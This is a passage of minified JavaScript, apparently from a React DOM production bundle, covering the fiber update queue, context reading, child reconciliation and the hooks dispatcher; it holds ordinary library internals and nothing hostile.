  }
}
function Mn(e, t) {
  (Kl = e),
    (ji = Tn = null),
    (e = e.dependencies),
    e !== null &&
      e.firstContext !== null &&
      (e.lanes & t && (Ce = !0), (e.firstContext = null));
}
function Ve(e) {
  var t = e._currentValue;
  if (ji !== e)
    if (((e = { context: e, memoizedValue: t, next: null }), Tn === null)) {
      if (Kl === null) throw Error(E(308));
      (Tn = e), (Kl.dependencies = { lanes: 0, firstContext: e });
    } else Tn = Tn.next = e;
  return t;
}
var nn = null;
function Fi(e) {
  nn === null ? (nn = [e]) : nn.push(e);
}
function Gc(e, t, n, r) {
  var l = t.interleaved;
  return (
    l === null ? ((n.next = n), Fi(t)) : ((n.next = l.next), (l.next = n)),
    (t.interleaved = n),
    kt(e, r)
  );
}
function kt(e, t) {
  e.lanes |= t;
  var n = e.alternate;
  for (n !== null && (n.lanes |= t), n = e, e = e.return; e !== null; )
    (e.childLanes |= t),
      (n = e.alternate),
      n !== null && (n.childLanes |= t),
      (n = e),
      (e = e.return);
  return n.tag === 3 ? n.stateNode : null;
}
var Tt = !1;
function Ri(e) {
  e.updateQueue = {
    baseState: e.memoizedState,
    firstBaseUpdate: null,
    lastBaseUpdate: null,
    shared: { pending: null, interleaved: null, lanes: 0 },
    effects: null,
  };
}
function Xc(e, t) {
  (e = e.updateQueue),
    t.updateQueue === e &&
      (t.updateQueue = {
        baseState: e.baseState,
        firstBaseUpdate: e.firstBaseUpdate,
        lastBaseUpdate: e.lastBaseUpdate,
        shared: e.shared,
        effects: e.effects,
      });
}
function yt(e, t) {
  return {
    eventTime: e,
    lane: t,
    tag: 0,
    payload: null,
    callback: null,
    next: null,
  };
}
function zt(e, t, n) {
  var r = e.updateQueue;
  if (r === null) return null;
  if (((r = r.shared), O & 2)) {
    var l = r.pending;
    return (
      l === null ? (t.next = t) : ((t.next = l.next), (l.next = t)),
      (r.pending = t),
      kt(e, n)
    );
  }
  return (
    (l = r.interleaved),
    l === null ? ((t.next = t), Fi(r)) : ((t.next = l.next), (l.next = t)),
    (r.interleaved = t),
    kt(e, n)
  );
}
function Cl(e, t, n) {
  if (
    ((t = t.updateQueue), t !== null && ((t = t.shared), (n & 4194240) !== 0))
  ) {
    var r = t.lanes;
    (r &= e.pendingLanes), (n |= r), (t.lanes = n), wi(e, n);
  }
}
function tu(e, t) {
  var n = e.updateQueue,
    r = e.alternate;
  if (r !== null && ((r = r.updateQueue), n === r)) {
    var l = null,
      a = null;
    if (((n = n.firstBaseUpdate), n !== null)) {
      do {
        var o = {
          eventTime: n.eventTime,
          lane: n.lane,
          tag: n.tag,
          payload: n.payload,
          callback: n.callback,
          next: null,
        };
        a === null ? (l = a = o) : (a = a.next = o), (n = n.next);
      } while (n !== null);
      a === null ? (l = a = t) : (a = a.next = t);
    } else l = a = t;
    (n = {
      baseState: r.baseState,
      firstBaseUpdate: l,
      lastBaseUpdate: a,
      shared: r.shared,
      effects: r.effects,
    }),
      (e.updateQueue = n);
    return;
  }
  (e = n.lastBaseUpdate),
    e === null ? (n.firstBaseUpdate = t) : (e.next = t),
    (n.lastBaseUpdate = t);
}
function Yl(e, t, n, r) {
  var l = e.updateQueue;
  Tt = !1;
  var a = l.firstBaseUpdate,
    o = l.lastBaseUpdate,
    i = l.shared.pending;
  if (i !== null) {
    l.shared.pending = null;
    var s = i,
      u = s.next;
    (s.next = null), o === null ? (a = u) : (o.next = u), (o = s);
    var d = e.alternate;
    d !== null &&
      ((d = d.updateQueue),
      (i = d.lastBaseUpdate),
      i !== o &&
        (i === null ? (d.firstBaseUpdate = u) : (i.next = u),
        (d.lastBaseUpdate = s)));
  }
  if (a !== null) {
    var v = l.baseState;
    (o = 0), (d = u = s = null), (i = a);
    do {
      var g = i.lane,
        y = i.eventTime;
      if ((r & g) === g) {
        d !== null &&
          (d = d.next =
            {
              eventTime: y,
              lane: 0,
              tag: i.tag,
              payload: i.payload,
              callback: i.callback,
              next: null,
            });
        e: {
          var w = e,
            x = i;
          switch (((g = t), (y = n), x.tag)) {
            case 1:
              if (((w = x.payload), typeof w == "function")) {
                v = w.call(y, v, g);
                break e;
              }
              v = w;
              break e;
            case 3:
              w.flags = (w.flags & -65537) | 128;
            case 0:
              if (
                ((w = x.payload),
                (g = typeof w == "function" ? w.call(y, v, g) : w),
                g == null)
              )
                break e;
              v = J({}, v, g);
              break e;
            case 2:
              Tt = !0;
          }
        }
        i.callback !== null &&
          i.lane !== 0 &&
          ((e.flags |= 64),
          (g = l.effects),
          g === null ? (l.effects = [i]) : g.push(i));
      } else
        (y = {
          eventTime: y,
          lane: g,
          tag: i.tag,
          payload: i.payload,
          callback: i.callback,
          next: null,
        }),
          d === null ? ((u = d = y), (s = v)) : (d = d.next = y),
          (o |= g);
      if (((i = i.next), i === null)) {
        if (((i = l.shared.pending), i === null)) break;
        (g = i),
          (i = g.next),
          (g.next = null),
          (l.lastBaseUpdate = g),
          (l.shared.pending = null);
      }
    } while (!0);
    if (
      (d === null && (s = v),
      (l.baseState = s),
      (l.firstBaseUpdate = u),
      (l.lastBaseUpdate = d),
      (t = l.shared.interleaved),
      t !== null)
    ) {
      l = t;
      do (o |= l.lane), (l = l.next);
      while (l !== t);
    } else a === null && (l.shared.lanes = 0);
    (pn |= o), (e.lanes = o), (e.memoizedState = v);
  }
}
function nu(e, t, n) {
  if (((e = t.effects), (t.effects = null), e !== null))
    for (t = 0; t < e.length; t++) {
      var r = e[t],
        l = r.callback;
      if (l !== null) {
        if (((r.callback = null), (r = n), typeof l != "function"))
          throw Error(E(191, l));
        l.call(r);
      }
    }
}
var Zc = new Gu.Component().refs;
function Oo(e, t, n, r) {
  (t = e.memoizedState),
    (n = n(r, t)),
    (n = n == null ? t : J({}, t, n)),
    (e.memoizedState = n),
    e.lanes === 0 && (e.updateQueue.baseState = n);
}
var pa = {
  isMounted: function (e) {
    return (e = e._reactInternals) ? vn(e) === e : !1;
  },
  enqueueSetState: function (e, t, n) {
    e = e._reactInternals;
    var r = ke(),
      l = Wt(e),
      a = yt(r, l);
    (a.payload = t),
      n != null && (a.callback = n),
      (t = zt(e, a, l)),
      t !== null && (rt(t, e, l, r), Cl(t, e, l));
  },
  enqueueReplaceState: function (e, t, n) {
    e = e._reactInternals;
    var r = ke(),
      l = Wt(e),
      a = yt(r, l);
    (a.tag = 1),
      (a.payload = t),
      n != null && (a.callback = n),
      (t = zt(e, a, l)),
      t !== null && (rt(t, e, l, r), Cl(t, e, l));
  },
  enqueueForceUpdate: function (e, t) {
    e = e._reactInternals;
    var n = ke(),
      r = Wt(e),
      l = yt(n, r);
    (l.tag = 2),
      t != null && (l.callback = t),
      (t = zt(e, l, r)),
      t !== null && (rt(t, e, r, n), Cl(t, e, r));
  },
};
function ru(e, t, n, r, l, a, o) {
  return (
    (e = e.stateNode),
    typeof e.shouldComponentUpdate == "function"
      ? e.shouldComponentUpdate(r, a, o)
      : t.prototype && t.prototype.isPureReactComponent
      ? !Fr(n, r) || !Fr(l, a)
      : !0
  );
}
function Jc(e, t, n) {
  var r = !1,
    l = Vt,
    a = t.contextType;
  return (
    typeof a == "object" && a !== null
      ? (a = Ve(a))
      : ((l = Te(t) ? cn : xe.current),
        (r = t.contextTypes),
        (a = (r = r != null) ? An(e, l) : Vt)),
    (t = new t(n, a)),
    (e.memoizedState = t.state !== null && t.state !== void 0 ? t.state : null),
    (t.updater = pa),
    (e.stateNode = t),
    (t._reactInternals = e),
    r &&
      ((e = e.stateNode),
      (e.__reactInternalMemoizedUnmaskedChildContext = l),
      (e.__reactInternalMemoizedMaskedChildContext = a)),
    t
  );
}
function lu(e, t, n, r) {
  (e = t.state),
    typeof t.componentWillReceiveProps == "function" &&
      t.componentWillReceiveProps(n, r),
    typeof t.UNSAFE_componentWillReceiveProps == "function" &&
      t.UNSAFE_componentWillReceiveProps(n, r),
    t.state !== e && pa.enqueueReplaceState(t, t.state, null);
}
function zo(e, t, n, r) {
  var l = e.stateNode;
  (l.props = n), (l.state = e.memoizedState), (l.refs = Zc), Ri(e);
  var a = t.contextType;
  typeof a == "object" && a !== null
    ? (l.context = Ve(a))
    : ((a = Te(t) ? cn : xe.current), (l.context = An(e, a))),
    (l.state = e.memoizedState),
    (a = t.getDerivedStateFromProps),
    typeof a == "function" && (Oo(e, t, a, n), (l.state = e.memoizedState)),
    typeof t.getDerivedStateFromProps == "function" ||
      typeof l.getSnapshotBeforeUpdate == "function" ||
      (typeof l.UNSAFE_componentWillMount != "function" &&
        typeof l.componentWillMount != "function") ||
      ((t = l.state),
      typeof l.componentWillMount == "function" && l.componentWillMount(),
      typeof l.UNSAFE_componentWillMount == "function" &&
        l.UNSAFE_componentWillMount(),
      t !== l.state && pa.enqueueReplaceState(l, l.state, null),
      Yl(e, n, l, r),
      (l.state = e.memoizedState)),
    typeof l.componentDidMount == "function" && (e.flags |= 4194308);
}
function ar(e, t, n) {
  if (
    ((e = n.ref), e !== null && typeof e != "function" && typeof e != "object")
  ) {
    if (n._owner) {
      if (((n = n._owner), n)) {
        if (n.tag !== 1) throw Error(E(309));
        var r = n.stateNode;
      }
      if (!r) throw Error(E(147, e));
      var l = r,
        a = "" + e;
      return t !== null &&
        t.ref !== null &&
        typeof t.ref == "function" &&
        t.ref._stringRef === a
        ? t.ref
        : ((t = function (o) {
            var i = l.refs;
            i === Zc && (i = l.refs = {}),
              o === null ? delete i[a] : (i[a] = o);
          }),
          (t._stringRef = a),
          t);
    }
    if (typeof e != "string") throw Error(E(284));
    if (!n._owner) throw Error(E(290, e));
  }
  return e;
}
function ml(e, t) {
  throw (
    ((e = Object.prototype.toString.call(t)),
    Error(
      E(
        31,
        e === "[object Object]"
          ? "object with keys {" + Object.keys(t).join(", ") + "}"
          : e
      )
    ))
  );
}
function au(e) {
  var t = e._init;
  return t(e._payload);
}
function qc(e) {
  function t(m, c) {
    if (e) {
      var h = m.deletions;
      h === null ? ((m.deletions = [c]), (m.flags |= 16)) : h.push(c);
    }
  }
  function n(m, c) {
    if (!e) return null;
    for (; c !== null; ) t(m, c), (c = c.sibling);
    return null;
  }
  function r(m, c) {
    for (m = new Map(); c !== null; )
      c.key !== null ? m.set(c.key, c) : m.set(c.index, c), (c = c.sibling);
    return m;
  }
  function l(m, c) {
    return (m = Ut(m, c)), (m.index = 0), (m.sibling = null), m;
  }
  function a(m, c, h) {
    return (
      (m.index = h),
      e
        ? ((h = m.alternate),
          h !== null
            ? ((h = h.index), h < c ? ((m.flags |= 2), c) : h)
            : ((m.flags |= 2), c))
        : ((m.flags |= 1048576), c)
    );
  }
  function o(m) {
    return e && m.alternate === null && (m.flags |= 2), m;
  }
  function i(m, c, h, b) {
    return c === null || c.tag !== 6
      ? ((c = Xa(h, m.mode, b)), (c.return = m), c)
      : ((c = l(c, h)), (c.return = m), c);
  }
  function s(m, c, h, b) {
    var S = h.type;
    return S === xn
      ? d(m, c, h.props.children, b, h.key)
      : c !== null &&
        (c.elementType === S ||
          (typeof S == "object" &&
            S !== null &&
            S.$$typeof === Pt &&
            au(S) === c.type))
      ? ((b = l(c, h.props)), (b.ref = ar(m, c, h)), (b.return = m), b)
      : ((b = _l(h.type, h.key, h.props, null, m.mode, b)),
        (b.ref = ar(m, c, h)),
        (b.return = m),
        b);
  }
  function u(m, c, h, b) {
    return c === null ||
      c.tag !== 4 ||
      c.stateNode.containerInfo !== h.containerInfo ||
      c.stateNode.implementation !== h.implementation
      ? ((c = Za(h, m.mode, b)), (c.return = m), c)
      : ((c = l(c, h.children || [])), (c.return = m), c);
  }
  function d(m, c, h, b, S) {
    return c === null || c.tag !== 7
      ? ((c = sn(h, m.mode, b, S)), (c.return = m), c)
      : ((c = l(c, h)), (c.return = m), c);
  }
  function v(m, c, h) {
    if ((typeof c == "string" && c !== "") || typeof c == "number")
      return (c = Xa("" + c, m.mode, h)), (c.return = m), c;
    if (typeof c == "object" && c !== null) {
      switch (c.$$typeof) {
        case rl:
          return (
            (h = _l(c.type, c.key, c.props, null, m.mode, h)),
            (h.ref = ar(m, null, c)),
            (h.return = m),
            h
          );
        case wn:
          return (c = Za(c, m.mode, h)), (c.return = m), c;
        case Pt:
          var b = c._init;
          return v(m, b(c._payload), h);
      }
      if (fr(c) || er(c))
        return (c = sn(c, m.mode, h, null)), (c.return = m), c;
      ml(m, c);
    }
    return null;
  }
  function g(m, c, h, b) {
    var S = c !== null ? c.key : null;
    if ((typeof h == "string" && h !== "") || typeof h == "number")
      return S !== null ? null : i(m, c, "" + h, b);
    if (typeof h == "object" && h !== null) {
      switch (h.$$typeof) {
        case rl:
          return h.key === S ? s(m, c, h, b) : null;
        case wn:
          return h.key === S ? u(m, c, h, b) : null;
        case Pt:
          return (S = h._init), g(m, c, S(h._payload), b);
      }
      if (fr(h) || er(h)) return S !== null ? null : d(m, c, h, b, null);
      ml(m, h);
    }
    return null;
  }
  function y(m, c, h, b, S) {
    if ((typeof b == "string" && b !== "") || typeof b == "number")
      return (m = m.get(h) || null), i(c, m, "" + b, S);
    if (typeof b == "object" && b !== null) {
      switch (b.$$typeof) {
        case rl:
          return (m = m.get(b.key === null ? h : b.key) || null), s(c, m, b, S);
        case wn:
          return (m = m.get(b.key === null ? h : b.key) || null), u(c, m, b, S);
        case Pt:
          var N = b._init;
          return y(m, c, h, N(b._payload), S);
      }
      if (fr(b) || er(b)) return (m = m.get(h) || null), d(c, m, b, S, null);
      ml(c, b);
    }
    return null;
  }
  function w(m, c, h, b) {
    for (
      var S = null, N = null, P = c, C = (c = 0), I = null;
      P !== null && C < h.length;
      C++
    ) {
      P.index > C ? ((I = P), (P = null)) : (I = P.sibling);
      var T = g(m, P, h[C], b);
      if (T === null) {
        P === null && (P = I);
        break;
      }
      e && P && T.alternate === null && t(m, P),
        (c = a(T, c, C)),
        N === null ? (S = T) : (N.sibling = T),
        (N = T),
        (P = I);
    }
    if (C === h.length) return n(m, P), Y && Jt(m, C), S;
    if (P === null) {
      for (; C < h.length; C++)
        (P = v(m, h[C], b)),
          P !== null &&
            ((c = a(P, c, C)), N === null ? (S = P) : (N.sibling = P), (N = P));
      return Y && Jt(m, C), S;
    }
    for (P = r(m, P); C < h.length; C++)
      (I = y(P, m, C, h[C], b)),
        I !== null &&
          (e && I.alternate !== null && P.delete(I.key === null ? C : I.key),
          (c = a(I, c, C)),
          N === null ? (S = I) : (N.sibling = I),
          (N = I));
    return (
      e &&
        P.forEach(function (A) {
          return t(m, A);
        }),
      Y && Jt(m, C),
      S
    );
  }
  function x(m, c, h, b) {
    var S = er(h);
    if (typeof S != "function") throw Error(E(150));
    if (((h = S.call(h)), h == null)) throw Error(E(151));
    for (
      var N = (S = null), P = c, C = (c = 0), I = null, T = h.next();
      P !== null && !T.done;
      C++, T = h.next()
    ) {
      P.index > C ? ((I = P), (P = null)) : (I = P.sibling);
      var A = g(m, P, T.value, b);
      if (A === null) {
        P === null && (P = I);
        break;
      }
      e && P && A.alternate === null && t(m, P),
        (c = a(A, c, C)),
        N === null ? (S = A) : (N.sibling = A),
        (N = A),
        (P = I);
    }
    if (T.done) return n(m, P), Y && Jt(m, C), S;
    if (P === null) {
      for (; !T.done; C++, T = h.next())
        (T = v(m, T.value, b)),
          T !== null &&
            ((c = a(T, c, C)), N === null ? (S = T) : (N.sibling = T), (N = T));
      return Y && Jt(m, C), S;
    }
    for (P = r(m, P); !T.done; C++, T = h.next())
      (T = y(P, m, C, T.value, b)),
        T !== null &&
          (e && T.alternate !== null && P.delete(T.key === null ? C : T.key),
          (c = a(T, c, C)),
          N === null ? (S = T) : (N.sibling = T),
          (N = T));
    return (
      e &&
        P.forEach(function (fe) {
          return t(m, fe);
        }),
      Y && Jt(m, C),
      S
    );
  }
  function k(m, c, h, b) {
    if (
      (typeof h == "object" &&
        h !== null &&
        h.type === xn &&
        h.key === null &&
        (h = h.props.children),
      typeof h == "object" && h !== null)
    ) {
      switch (h.$$typeof) {
        case rl:
          e: {
            for (var S = h.key, N = c; N !== null; ) {
              if (N.key === S) {
                if (((S = h.type), S === xn)) {
                  if (N.tag === 7) {
                    n(m, N.sibling),
                      (c = l(N, h.props.children)),
                      (c.return = m),
                      (m = c);
                    break e;
                  }
                } else if (
                  N.elementType === S ||
                  (typeof S == "object" &&
                    S !== null &&
                    S.$$typeof === Pt &&
                    au(S) === N.type)
                ) {
                  n(m, N.sibling),
                    (c = l(N, h.props)),
                    (c.ref = ar(m, N, h)),
                    (c.return = m),
                    (m = c);
                  break e;
                }
                n(m, N);
                break;
              } else t(m, N);
              N = N.sibling;
            }
            h.type === xn
              ? ((c = sn(h.props.children, m.mode, b, h.key)),
                (c.return = m),
                (m = c))
              : ((b = _l(h.type, h.key, h.props, null, m.mode, b)),
                (b.ref = ar(m, c, h)),
                (b.return = m),
                (m = b));
          }
          return o(m);
        case wn:
          e: {
            for (N = h.key; c !== null; ) {
              if (c.key === N)
                if (
                  c.tag === 4 &&
                  c.stateNode.containerInfo === h.containerInfo &&
                  c.stateNode.implementation === h.implementation
                ) {
                  n(m, c.sibling),
                    (c = l(c, h.children || [])),
                    (c.return = m),
                    (m = c);
                  break e;
                } else {
                  n(m, c);
                  break;
                }
              else t(m, c);
              c = c.sibling;
            }
            (c = Za(h, m.mode, b)), (c.return = m), (m = c);
          }
          return o(m);
        case Pt:
          return (N = h._init), k(m, c, N(h._payload), b);
      }
      if (fr(h)) return w(m, c, h, b);
      if (er(h)) return x(m, c, h, b);
      ml(m, h);
    }
    return (typeof h == "string" && h !== "") || typeof h == "number"
      ? ((h = "" + h),
        c !== null && c.tag === 6
          ? (n(m, c.sibling), (c = l(c, h)), (c.return = m), (m = c))
          : (n(m, c), (c = Xa(h, m.mode, b)), (c.return = m), (m = c)),
        o(m))
      : n(m, c);
  }
  return k;
}
var Un = qc(!0),
  ed = qc(!1),
  Gr = {},
  ct = Kt(Gr),
  Dr = Kt(Gr),
  Or = Kt(Gr);
function rn(e) {
  if (e === Gr) throw Error(E(174));
  return e;
}
function Ii(e, t) {
  switch ((B(Or, t), B(Dr, e), B(ct, Gr), (e = t.nodeType), e)) {
    case 9:
    case 11:
      t = (t = t.documentElement) ? t.namespaceURI : go(null, "");
      break;
    default:
      (e = e === 8 ? t.parentNode : t),
        (t = e.namespaceURI || null),
        (e = e.tagName),
        (t = go(t, e));
  }
  Q(ct), B(ct, t);
}
function Bn() {
  Q(ct), Q(Dr), Q(Or);
}
function td(e) {
  rn(Or.current);
  var t = rn(ct.current),
    n = go(t, e.type);
  t !== n && (B(Dr, e), B(ct, n));
}
function Mi(e) {
  Dr.current === e && (Q(ct), Q(Dr));
}
var X = Kt(0);
function Gl(e) {
  for (var t = e; t !== null; ) {
    if (t.tag === 13) {
      var n = t.memoizedState;
      if (
        n !== null &&
        ((n = n.dehydrated), n === null || n.data === "$?" || n.data === "$!")
      )
        return t;
    } else if (t.tag === 19 && t.memoizedProps.revealOrder !== void 0) {
      if (t.flags & 128) return t;
    } else if (t.child !== null) {
      (t.child.return = t), (t = t.child);
      continue;
    }
    if (t === e) break;
    for (; t.sibling === null; ) {
      if (t.return === null || t.return === e) return null;
      t = t.return;
    }
    (t.sibling.return = t.return), (t = t.sibling);
  }
  return null;
}
var Ha = [];
function Di() {
  for (var e = 0; e < Ha.length; e++)
    Ha[e]._workInProgressVersionPrimary = null;
  Ha.length = 0;
}
var Pl = Et.ReactCurrentDispatcher,
  Va = Et.ReactCurrentBatchConfig,
  fn = 0,
  Z = null,
  ie = null,
  ce = null,
  Xl = !1,
  br = !1,
  zr = 0,
  gm = 0;
function ve() {
  throw Error(E(321));
}
function Oi(e, t) {
  if (t === null) return !1;
  for (var n = 0; n < t.length && n < e.length; n++)
    if (!lt(e[n], t[n])) return !1;
  return !0;
}
function zi(e, t, n, r, l, a) {
  if (
    ((fn = a),
    (Z = t),
    (t.memoizedState = null),
    (t.updateQueue = null),
    (t.lanes = 0),
    (Pl.current = e === null || e.memoizedState === null ? bm : km),
    (e = n(r, l)),
    br)
  ) {
    a = 0;
    do {
      if (((br = !1), (zr = 0), 25 <= a)) throw Error(E(301));
      (a += 1),
        (ce = ie = null),
        (t.updateQueue = null),
        (Pl.current = Sm),
        (e = n(r, l));
    } while (br);
  }
  if (
    ((Pl.current = Zl),
    (t = ie !== null && ie.next !== null),
    (fn = 0),
    (ce = ie = Z = null),
    (Xl = !1),
    t)
  )
    throw Error(E(300));
  return e;
}
function Ai() {
  var e = zr !== 0;
  return (zr = 0), e;
}
function it() {
  var e = {
    memoizedState: null,
    baseState: null,
    baseQueue: null,
    queue: null,
    next: null,
  };
  return ce === null ? (Z.memoizedState = ce = e) : (ce = ce.next = e), ce;
}
function Qe() {
  if (ie === null) {
    var e = Z.alternate;
    e = e !== null ? e.memoizedState : null;
  } else e = ie.next;
  var t = ce === null ? Z.memoizedState : ce.next;
  if (t !== null) (ce = t), (ie = e);
  else {
    if (e === null) throw Error(E(310));
    (ie = e),
      (e = {
        memoizedState: ie.memoizedState,
        baseState: ie.baseState,
        baseQueue: ie.baseQueue,
        queue: ie.queue,
        next: null,
      }),
      ce === null ? (Z.memoizedState = ce = e) : (ce = ce.next = e);
  }
  return ce;
}
function Ar(e, t) {
  return typeof t == "function" ? t(e) : t;
}
function Qa(e) {
  var t = Qe(),
    n = t.queue;
  if (n === null) throw Error(E(311));
  n.lastRenderedReducer = e;
  var r = ie,
    l = r.baseQueue,
    a = n.pending;
  if (a !== null) {
    if (l !== null) {
      var o = l.next;
      (l.next = a.next), (a.next = o);
    }
    (r.baseQueue = l = a), (n.pending = null);
  }
  if (l !== null) {
    (a = l.next), (r = r.baseState);
    var i = (o = null),
      s = null,
      u = a;
    do {
      var d = u.lane;
      if ((fn & d) === d)
        s !== null &&
          (s = s.next =
            {
              lane: 0,
              action: u.action,
              hasEagerState: u.hasEagerState,
              eagerState: u.eagerState,
              next: null,
            }),
          (r = u.hasEagerState ? u.eagerState : e(r, u.action));
      else {
        var v = {
          lane: d,
          action: u.action,
          hasEagerState: u.hasEagerState,
          eagerState: u.eagerState,
          next: null,
        };
        s === null ? ((i = s = v), (o = r)) : (s = s.next = v),
          (Z.lanes |= d),
          (pn |= d);
      }
      u = u.next;
    } while (u !== null && u !== a);
    s === null ? (o = r) : (s.next = i),
      lt(r, t.memoizedState) || (Ce = !0),
      (t.memoizedState = r),
      (t.baseState = o),
      (t.baseQueue = s),
      (n.lastRenderedState = r);
  }
  if (((e = n.interleaved), e !== null)) {
    l = e;
    do (a = l.lane), (Z.lanes |= a), (pn |= a), (l = l.next);
    while (l !== e);
  } else l === null && (n.lanes = 0);
  return [t.memoizedState, n.dispatch];
}
function Ka(e) {
  var t = Qe(),
    n = t.queue;
  if (n === null) throw Error(E(311));
  n.lastRenderedReducer = e;
  var r = n.dispatch,
    l = n.pending,
    a = t.memoizedState;
  if (l !== null) {
    n.pending = null;
    var o = (l = l.next);
    do (a = e(a, o.action)), (o = o.next);
    while (o !== l);
    lt(a, t.memoizedState) || (Ce = !0),
      (t.memoizedState = a),
      t.baseQueue === null && (t.baseState = a),
      (n.lastRenderedState = a);
  }
  return [a, r];
}
function nd() {}
function rd(e, t) {
  var n = Z,
    r = Qe(),
    l = t(),
    a = !lt(r.memoizedState, l);
  if (
    (a && ((r.memoizedState = l), (Ce = !0)),
    (r = r.queue),
    Wi(od.bind(null, n, r, e), [e]),
    r.getSnapshot !== t || a || (ce !== null && ce.memoizedState.tag & 1))
  ) {
    if (
      ((n.flags |= 2048),
      Wr(9, ad.bind(null, n, r, l, t), void 0, null),
      de === null)
    )
      throw Error(E(349));
    fn & 30 || ld(n, t, l);
  }
  return l;
}
function ld(e, t, n) {
  (e.flags |= 16384),
    (e = { getSnapshot: t, value: n }),
    (t = Z.updateQueue),
    t === null
      ? ((t = { lastEffect: null, stores: null }),
        (Z.updateQueue = t),
        (t.stores = [e]))
      : ((n = t.stores), n === null ? (t.stores = [e]) : n.push(e));
}
function ad(e, t, n, r) {
  (t.value = n), (t.getSnapshot = r), id(t) && sd(e);
}
function od(e, t, n) {
  return n(function () {
    id(t) && sd(e);
  });
}
function id(e) {
  var t = e.getSnapshot;
  e = e.value;
  try {
    var n = t();
    return !lt(e, n);
  } catch {
    return !0;
  }
}
function sd(e) {
  var t = kt(e, 1);
  t !== null && rt(t, e, 1, -1);
}
function ou(e) {
  var t = it();
  return (
    typeof e == "function" && (e = e()),
    (t.memoizedState = t.baseState = e),
    (e = {
      pending: null,
      interleaved: null,
      lanes: 0,
      dispatch: null,
      lastRenderedReducer: Ar,
      lastRenderedState: e,
    }),
    (t.queue = e),
    (e = e.dispatch = xm.bind(null, Z, e)),
    [t.memoizedState, e]
  );
}
function Wr(e, t, n, r) {
  return (
    (e = { tag: e, create: t, destroy: n, deps: r, next: null }),
    (t = Z.updateQueue),
    t === null
      ? ((t = { lastEffect: null, stores: null }),
        (Z.updateQueue = t),
        (t.lastEffect = e.next = e))
      : ((n = t.lastEffect),
        n === null
          ? (t.lastEffect = e.next = e)
          : ((r = n.next), (n.next = e), (e.next = r), (t.lastEffect = e))),
    e
  );
}
function ud() {
  return Qe().memoizedState;
}
function Tl(e, t, n, r) {
  var l = it();
  (Z.flags |= e),
    (l.memoizedState = Wr(1 | t, n, void 0, r === void 0 ? null : r));
}
function ma(e, t, n, r) {
  var l = Qe();
  r = r === void 0 ? null : r;
  var a = void 0;
  if (ie !== null) {
    var o = ie.memoizedState;
    if (((a = o.destroy), r !== null && Oi(r, o.deps))) {
      l.memoizedState = Wr(t, n, a, r);
      return;
    }
  }
  (Z.flags |= e), (l.memoizedState = Wr(1 | t, n, a, r));
}
function iu(e, t) {
  return Tl(8390656, 8, e, t);
}
function Wi(e, t) {
  return ma(2048, 8, e, t);
}
function cd(e, t) {
  return ma(4, 2, e, t);
}
function dd(e, t) {
  return ma(4, 4, e, t);
}
function fd(e, t) {
  if (typeof t == "function")
    return (
      (e = e()),
      t(e),
      function () {
        t(null);
      }
    );
  if (t != null)
    return (
      (e = e()),
      (t.current = e),
      function () {
        t.current = null;
      }
    );
}
function pd(e, t, n) {
  return (
    (n = n != null ? n.concat([e]) : null), ma(4, 4, fd.bind(null, t, e), n)
  );
}
function Ui() {}
function md(e, t) {
  var n = Qe();
  t = t === void 0 ? null : t;
  var r = n.memoizedState;
  return r !== null && t !== null && Oi(t, r[1])
    ? r[0]
    : ((n.memoizedState = [e, t]), e);
}
function hd(e, t) {
  var n = Qe();
  t = t === void 0 ? null : t;
  var r = n.memoizedState;
  return r !== null && t !== null && Oi(t, r[1])
    ? r[0]
    : ((e = e()), (n.memoizedState = [e, t]), e);
}
function vd(e, t, n) {
  return fn & 21
    ? (lt(n, t) || ((n = wc()), (Z.lanes |= n), (pn |= n), (e.baseState = !0)),
      t)
    : (e.baseState && ((e.baseState = !1), (Ce = !0)), (e.memoizedState = n));
}
function ym(e, t) {
  var n = z;
  (z = n !== 0 && 4 > n ? n : 4), e(!0);
  var r = Va.transition;
  Va.transition = {};
  try {
    e(!1), t();
  } finally {
    (z = n), (Va.transition = r);
  }
}
function gd() {
  return Qe().memoizedState;
}
function wm(e, t, n) {
  var r = Wt(e);
  if (
    ((n = {
      lane: r,
      action: n,
      hasEagerState: !1,
      eagerState: null,
      next: null,
    }),
    yd(e))
  )
    wd(t, n);
  else if (((n = Gc(e, t, n, r)), n !== null)) {
    var l = ke();
    rt(n, e, r, l), xd(n, t, r);
  }
}
function xm(e, t, n) {
  var r = Wt(e),
    l = { lane: r, action: n, hasEagerState: !1, eagerState: null, next: null };
  if (yd(e)) wd(t, l);
  else {
    var a = e.alternate;
    if (
      e.lanes === 0 &&
      (a === null || a.lanes === 0) &&
      ((a = t.lastRenderedReducer), a !== null)
    )
      try {
        var o = t.lastRenderedState,
          i = a(o, n);
        if (((l.hasEagerState = !0), (l.eagerState = i), lt(i, o))) {
          var s = t.interleaved;
          s === null
            ? ((l.next = l), Fi(t))
            : ((l.next = s.next), (s.next = l)),
            (t.interleaved = l);
          return;
        }
      } catch {
      } finally {
      }
    (n = Gc(e, t, l, r)),
      n !== null && ((l = ke()), rt(n, e, r, l), xd(n, t, r));
  }
}
function yd(e) {
  var t = e.alternate;
  return e === Z || (t !== null && t === Z);
}
function wd(e, t) {
  br = Xl = !0;
  var n = e.pending;
  n === null ? (t.next = t) : ((t.next = n.next), (n.next = t)),
    (e.pending = t);
}
function xd(e, t, n) {
  if (n & 4194240) {
    var r = t.lanes;
    (r &= e.pendingLanes), (n |= r), (t.lanes = n), wi(e, n);
  }
}
var Zl = {
    readContext: Ve,
    useCallback: ve,
    useContext: ve,
    useEffect: ve,
    useImperativeHandle: ve,
    useInsertionEffect: ve,
    useLayoutEffect: ve,
    useMemo: ve,
    useReducer: ve,
    useRef: ve,
    useState: ve,
    useDebugValue: ve,
    useDeferredValue: ve,
    useTransition: ve,
    useMutableSource: ve,
    useSyncExternalStore: ve,
    useId: ve,
    unstable_isNewReconciler: !1,
  },
  bm = {
    readContext: Ve,
    useCallback: function (e, t) {
      return (it().memoizedState = [e, t === void 0 ? null : t]), e;
    },
    useContext: Ve,
    useEffect: iu,
    useImperativeHandle: function (e, t, n) {
      return (
        (n = n != null ? n.concat([e]) : null),
        Tl(4194308, 4, fd.bind(null, t, e), n)
      );
    },
    useLayoutEffect: function (e, t) {
      return Tl(4194308, 4, e, t);
    },
    useInsertionEffect: function (e, t) {
      return Tl(4, 2, e, t);
    },
    useMemo: function (e, t) {
      var n = it();
      return (
        (t = t === void 0 ? null : t), (e = e()), (n.memoizedState = [e, t]), e
      );
    },
    useReducer: function (e, t, n) {
      var r = it();
      return (
        (t = n !== void 0 ? n(t) : t),
        (r.memoizedState = r.baseState = t),
        (e = {
          pending: null,
          interleaved: null,
          lanes: 0,
          dispatch: null,
          lastRenderedReducer: e,
